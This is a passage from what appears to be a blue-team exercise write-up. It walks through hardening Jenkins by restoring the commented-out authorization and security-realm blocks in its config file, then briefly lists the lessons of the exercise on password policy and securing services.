The final hardening step we will take is to lock down the Jenkins web app. When browsing to `/var/lib/jenkins`, the config file, `config.xml` can be found. There is a also a backup named `config.xml.bak`. We can assume that the administrator backed up the original config file before making changes to it.

Change this line of `config.xml.bak`:
```
<!--authorizationStrategy class="hudson.security.FullControlOnceLoggedInAuthorizationStrategy">   
    <denyAnonymousReadAccess>true</denyAnonymousReadAccess>
  </authorizationStrategy-->
  <!--securityRealm class="hudson.security.HudsonPrivateSecurityRealm">  
    <disableSignup>true</disableSignup>
    <enableCaptcha>false</enableCaptcha>
  </securityRealm-->
```

To:
```
<authorizationStrategy class="hudson.security.FullControlOnceLoggedInAuthorizationStrategy">   
    <denyAnonymousReadAccess>true</denyAnonymousReadAccess>
  </authorizationStrategy>
  <securityRealm class="hudson.security.HudsonPrivateSecurityRealm">  
    <disableSignup>true</disableSignup>
    <enableCaptcha>false</enableCaptcha>
  </securityRealm>
```

Then, remove the current config, copy the backup config to `config.xml`, and restart the service with `sudo systemctl restart jenkins`.

## TLDR
Hardening systems is the main task for blue teamers. It is important to ensure that users, files, and services, are set up to be as secure as possible. In the exersize, the users should have been adhereing to a more strict password policy. Additionally, the `jenkins` and `ssh` services should have been set up with security in mind. Furthermore, passwords should not be stored in cleartext in a script or file. 
 


# Day # - Title